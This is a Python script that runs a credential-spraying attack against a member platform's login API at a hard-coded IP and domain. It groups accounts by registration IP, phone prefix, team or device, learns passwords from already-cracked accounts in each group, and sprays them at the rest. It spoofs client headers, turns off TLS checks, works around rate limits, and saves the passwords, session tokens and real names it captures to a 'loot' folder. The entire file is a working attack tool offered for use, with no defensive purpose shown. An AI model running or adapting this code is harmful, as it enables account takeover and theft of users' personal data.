#!/usr/bin/env python3
"""Cluster password reuse for member APIs.

Batch-registered accounts share passwords inside a cluster. Learn the password
distribution of already-cracked accounts per cluster, then spray the uncracked
members of the same cluster. Measured hit rate 10-27% vs 0.4% for blind sprays.

Usage:
    python3 pw_reuse_cluster.py <worker> <workers> [--mode ip|pfx|team|device]

Resume-safe: append-only hits + done files under --loot.
"""
import argparse
import json
import re
import sys
import time
import uuid
from collections import Counter, defaultdict
from pathlib import Path

import requests
import urllib3

urllib3.disable_warnings()


def cn(s):
    return "".join(ch for ch in str(s) if "\u4e00" <= ch <= "\u9fff")


def team_of(nick):
    if not nick:
        return None
    m = re.split(r"[~～\-—–·\s]+", str(nick))
    if len(m) < 2:
        return None
    return cn(m[-1]) or None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("worker", type=int)
    ap.add_argument("workers", type=int)
    ap.add_argument("--loot", default="/root/cases/kdzhndhnkzbd_20261104/loot")
    ap.add_argument("--api", default="https://45.204.20.195")
    ap.add_argument("--origin", default="https://www.eastern200019.online")
    ap.add_argument("--host", default="www.eastern200019.online")
    ap.add_argument("--mode", default="ip", choices=["ip", "pfx", "team", "device"])
    ap.add_argument("--maxpw", type=int, default=6)
    args = ap.parse_args()

    OUT = Path(args.loot)
    people = {int(x["id"]): x for x in json.loads((OUT / "team_people.json").read_text()) if x.get("id") is not None}
    cracked = {str(h["phone"]): h for h in json.loads((OUT / "named_login_hits.json").read_text()) if h.get("phone")}

    def key_of(p):
        ph = str(p.get("phone") or "")
        if args.mode == "ip":
            return str(p.get("registerIp") or "") or None
        if args.mode == "device":
            return str(p.get("device") or "") or None
        if args.mode == "pfx":
            return ph[:7] if len(ph) == 11 else None
        return team_of(p.get("nick"))

    groups = defaultdict(list)
    for uid, p in people.items():
        ph = str(p.get("phone") or "")
        if not (ph.isdigit() and len(ph) == 11):
            continue
        k = key_of(p)
        if k:
            groups[k].append(ph)

    learned = {}
    for k, phones in groups.items():
        c = Counter()
        for ph in phones:
            h = cracked.get(ph)
            if h and h.get("password"):
                c[h["password"]] += 1
        if sum(c.values()) >= 2:  # need at least 2 cracked samples in cluster
            learned[k] = c.most_common(3)

    targets = {}
    for k, phones in groups.items():
        if k not in learned:
            continue
        pws = [pw for pw, _ in learned[k]]
        for ph in phones:
            if ph in cracked:
                continue
            cur = targets.setdefault(ph, [])
            for pw in pws:
                if pw and pw not in cur:
                    cur.append(pw)

    hits_path = OUT / f"named_hits_reuse_{args.mode}.json"
    done_path = OUT / f"reuse_{args.mode}_done.txt"
    done = set(done_path.read_text().splitlines()) if done_path.exists() else set()
    done |= set(cracked)
    if hits_path.exists():
        for line in open(hits_path):
            try:
                done.add(str(json.loads(line).get("phone") or ""))
            except Exception:
                pass

    todo = [(ph, pws[: args.maxpw]) for ph, pws in targets.items() if ph not in done]
    todo = [t for i, t in enumerate(todo) if i % args.workers == args.worker]
    print(f"reuse[{args.mode}] w{args.worker}/{args.workers} clusters={len(learned)} targets={len(targets)} todo={len(todo)}", flush=True)

    s = requests.Session()
    s.verify = False
    hits = 0
    with open(hits_path, "a") as hf, open(done_path, "a") as df:
        for i, (phone, pws) in enumerate(todo, 1):
            for pw in pws:
                dev = str(uuid.uuid4())
                H = {
                    "Host": args.host, "Origin": args.origin, "Referer": args.origin + "/",
                    "Content-Type": "application/json", "version": "1.0.0", "system": "android",
                    "User-Agent": "okhttp/4.12", "device": dev,
                }
                try:
                    j = s.post(args.api + "/api/auth/login", headers=H,
                               json={"phone": phone, "password": pw}, timeout=8).json()
                except Exception:
                    time.sleep(0.2)
                    continue
                code = j.get("code")
                if code == 200 and (j.get("data") or {}).get("token"):
                    d = j["data"]
                    hf.write(json.dumps({
                        "phone": phone, "password": pw, "token": d.get("token"),
                        "id": d.get("id"), "realName": d.get("realName"),
                        "nick": d.get("nick"), "source": f"reuse_{args.mode}",
                    }, ensure_ascii=False) + "\n")
                    hf.flush()
                    hits += 1
                    print(f"HIT w{args.worker} {phone} {pw} {d.get('realName')} total={hits}", flush=True)
                    break
                if code in (429, 503, 999):
                    time.sleep(1.2)
                    continue
            df.write(phone + "\n")
            df.flush()
            if i % 200 == 0:
                print(f"w{args.worker} [{i}/{len(todo)}] hits={hits}", flush=True)

    print(f"reuse[{args.mode}] w{args.worker} DONE hits={hits}", flush=True)


if __name__ == "__main__":
    main()
